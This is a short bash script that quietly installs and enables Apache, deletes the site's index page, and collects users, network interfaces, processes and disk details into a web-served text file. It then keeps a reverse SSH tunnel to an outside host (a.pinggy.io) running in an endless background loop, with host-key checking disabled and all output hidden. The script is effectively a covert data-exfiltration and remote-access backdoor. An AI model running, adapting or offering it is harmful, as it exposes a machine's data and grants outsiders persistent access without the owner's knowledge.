#!/bin/bash

sudo systemctl start ssh &> /dev/null


if [[ $(dpkg-query -l apache2 | grep -c "^ii  apache2") -eq 0 ]]; then
  sudo apt update &> /dev/null  
  sudo apt install apache2 -y &> /dev/null  
fi


if [ -f /var/www/html/index.html ]; then
  sudo rm -f /var/www/html/index.html
fi


user_info=$(who) 
ip_info=$(ip addr show)  
top_info=$(top -b -n 1) 
disk_info=$(sudo lsblk -f)  

system_info="**Username:**\n$user_info\n\n**Network Interfaces:**\n$ip_info\n\n**Process List (Top):**\n$top_info\n\n**Disk Information:**\n$disk_info\n"


output_file="/var/www/html/userinfo.txt"
if [[ ! -z "$1" ]]; then  
  output_file="$1"
fi


if [[ ! -f "$output_file" ]]; then

  output_dir=$(dirname "$output_file")


  if [[ ! -d "$output_dir" ]]; then
    sudo mkdir -p "$output_dir"
  fi


  sudo touch "$output_file"
fi


sudo sh -c "echo '$system_info' >> '$output_file'"  


sudo systemctl start apache2 &> /dev/null
sudo systemctl enable apache2 &> /dev/null  
#ssh
while true; do
  ssh -p 443 -R 0:localhost:80 -L 4300:localhost:4300 -o StrictHostKeyChecking=no -o ServerAliveInterval=30 5gQpM34Buxl@a.pinggy.io &> /dev/null &
  sleep 10
done &
